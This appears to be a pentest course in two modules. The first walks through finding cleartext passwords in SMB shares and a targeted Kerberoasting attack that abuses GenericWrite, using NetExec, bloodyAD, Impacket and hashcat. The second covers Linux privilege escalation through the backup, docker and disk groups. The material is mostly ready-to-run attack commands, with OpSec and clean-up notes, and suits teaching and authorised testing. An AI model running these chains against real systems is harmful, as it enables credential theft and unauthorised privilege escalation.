# Orchard: a made-up course

## Placeholder legend

> Every placeholder goes between angle brackets, like `<DOMAIN>`; the brackets go away when you fill it in. A name means the same thing, in the same format, everywhere in these notes.
> The examples are invented and consistent with each other. Their addresses come from the ranges reserved for documentation.

| Placeholder | What it is | Format | Made-up example | Do not confuse with |
|---|---|---|---|---|
| `<DOMAIN>` | Domain being worked on | FQDN | `north.example` | `<DOMAIN_DN>` |
| `<DOMAIN_DN>` | The domain in LDAP format. It already has every DC= | DN | `DC=north,DC=example` | `<DOMAIN>` |
| `<DC_IP>` | Domain controller, by address | IP | `192.0.2.10` | `<RHOST>` |
| `<RHOST>` | Remote machine the command connects to | IP | `192.0.2.40` | `<DC_IP>` |
| `<USER>` | Account you control: the one that logs in and runs the command | sAMAccountName | `u.example` | `<TARGET_USER>` |
| `<PASS>` | Password of `<USER>` | text | `Example-Key-1` | — |
| `<TARGET_USER>` | Account the command acts on | sAMAccountName | `t.example` | `<USER>` |
| `<HASH_FILE>` | File with the ticket to crack | file name | `ticket-example.txt` | — |

---

## Shares and Service Accounts

> Module 1/2 — Orchard: a made-up course
> Main tools: **NetExec**, **smbclient**, **BloodHound**, **bloodyAD**, **Impacket**, **hashcat**
> Placeholders: the common ones are in the general legend. The table below defines the ones used only here.

| Placeholder | What it is | Format | Made-up example | Do not confuse with |
|---|---|---|---|---|
| `<SHARE>` | Shared folder | name, without the path | `Example-Share` | — |
| `<FILE>` | File to read | name with extension | `script-example.ps1` | `<HASH_FILE>` |
| `<SPN>` | Service name that is added to the account | service/name | `http/example` | — |
| `<ORIGINAL_SPN>` | Service name the account had before | service/name | `mssql/example` | `<SPN>` |

From one ordinary account to the password of another one: first a password forgotten in a share, then a right that nobody reviewed.

### 1. Passwords forgotten in shares

Administrators leave scripts, backups and exported settings in shared folders, and any domain account can usually read them.

**Prerequisites:** a domain account, whatever its privileges, and access to SMB (445/tcp).

**Attack chain:** ordinary account → readable share → script with a password → service account.

#### Main path

```bash
nxc smb <RHOST> -u <USER> -p '<PASS>' --shares
nxc smb <RHOST> -u <USER> -p '<PASS>' -M spider_plus -o EXCLUDE_FILTER='print$,ipc$'
smbclient //<RHOST>/<SHARE> -U '<DOMAIN>\<USER>%<PASS>' -c 'get <FILE>'
```

- `--shares` lists the shares and what the account can do in each one.
- `spider_plus` walks the readable ones and saves the list of files as JSON. `EXCLUDE_FILTER` leaves shares out, and nothing is downloaded unless `DOWNLOAD_FLAG` is set.
- `-c` runs one order and leaves.

**Expected result:** at least one share with READ, and a file with credentials in clear text.

**OpSec:** walking every share opens many files in a short time, and that stands out. Before trying a password against several accounts, read the lockout policy and stay below the threshold:

```bash
nxc smb <DC_IP> -u <USER> -p '<PASS>' --pass-pol
```

**Clean-up:** nothing changes on the server. Delete the copies you downloaded.

#### Annex A — Listing shares with CrackMapExec

Same result with the older tool:

```bash
crackmapexec smb <RHOST> -u <USER> -p '<PASS>' --shares
```

> **Unverified:** CrackMapExec is no longer maintained and its options have not been checked here.

### 2. From GenericWrite to a password

Any domain user can ask for a service ticket of an account that has a service principal name (SPN), and part of that ticket is encrypted with a key made from its password. An account without SPN is safe from this, unless somebody can add one.

**Prerequisites:** **GenericWrite** over that specific account. Without it, the change is refused.

**Attack chain:** GenericWrite over `<TARGET_USER>` → temporary SPN → service ticket → password cracked offline.

#### Main path

```bash
bloodhound-python -c All -u <USER> -p '<PASS>' -d <DOMAIN> -ns <DC_IP> --zip
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' get object <TARGET_USER> --attr servicePrincipalName
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' set object <TARGET_USER> servicePrincipalName -v '<SPN>'
impacket-GetUserSPNs -dc-ip <DC_IP> '<DOMAIN>/<USER>:<PASS>' -request-user <TARGET_USER> -outputfile <HASH_FILE>
hashcat -m 13100 <HASH_FILE> /usr/share/wordlists/rockyou.txt
```

1. BloodHound shows who holds the right over whom.
2. Write down the SPNs the account has. They are needed for the clean-up.
3. `set object` replaces the whole value. If there were SPNs, add them again with one `-v` each.
4. `-request-user` asks for the ticket of that account only.
5. Mode 13100 is for service tickets. Mode 18200 is for AS-REP responses, a different attack.

**Expected result:** the password of `<TARGET_USER>`, if it is in the word list.

**OpSec:** the change of the attribute is logged (event 5136), and so is a request for an RC4 ticket (event 4769).

**Clean-up:** put back exactly what was there. With no `-v`, the attribute is left empty, which is only right if it was empty:

```bash
bloodyAD --host <DC_IP> -d <DOMAIN> -u <USER> -p '<PASS>' set object <TARGET_USER> servicePrincipalName -v '<ORIGINAL_SPN>'
```

#### Annex A — The same from Windows with PowerView

```powershell
Import-Module .\PowerView.ps1
Set-DomainObject -Identity <TARGET_USER> -Set @{serviceprincipalname='<SPN>'}
Get-DomainSPNTicket -SPN '<SPN>' -OutputFormat Hashcat
Set-DomainObject -Identity <TARGET_USER> -Set @{serviceprincipalname='<ORIGINAL_SPN>'}
```

Equivalent to steps 3 and 4 and to the clean-up of the main path.

#### Annex B — Finding other accounts with an SPN by LDAP

```bash
ldapsearch -x -H ldap://<DC_IP> -D '<USER>@<DOMAIN>' -w '<PASS>' -b '<DOMAIN_DN>' '(servicePrincipalName=*)' sAMAccountName
```

---

## Linux Groups

> Module 2/2 — Orchard: a made-up course
> Main tools: `id`, `getent`, `find`, `gpasswd`
> Placeholders: the common ones are in the general legend. The table below defines the ones used only here.

| Placeholder | What it is | Format | Made-up example | Do not confuse with |
|---|---|---|---|---|
| `<GROUP>` | Local group that opens the door | group name | `backup` | — |
| `<ARCHIVE>` | Archive of an old server | name | `archive-example` | — |

Root is not the only thing worth having on a Linux server. Some groups open the same doors with less noise.

### 1. Reading the password database through a group

| Group | What it gives |
|---|---|
| `backup` | Often, copies of `/etc/shadow` |
| `docker` | A container that mounts the whole disk |
| `disk` | The raw device |

**Prerequisites:** an account that belongs to one of them, or that can add itself, for example with `usermod` allowed in sudo.

**Attack chain:** sudo on `usermod` → membership of `<GROUP>` → copy of the password database.

#### Main path

```bash
id
sudo -l
sudo usermod -aG <GROUP> <USER>
ssh <USER>@<RHOST>
find / -group <GROUP> -readable -type f 2>/dev/null
```

**A new membership only takes effect in a new session.** That is why the fourth line logs in again.

**Expected result:** files that belong to the group and that a normal account cannot read.

**OpSec:** adding a member to a group is written to the authentication log.

**Clean-up:** leave the group. The account stays.

```bash
sudo gpasswd -d <USER> <GROUP>
```

#### Annex A — Exporting the archive of an old server

```bash
stillctl export --archive <ARCHIVE> --to /tmp/old.tar
rm -f /tmp/old.tar
```

> **Unverified:** the tool was not installed in the lab, so this was never run.
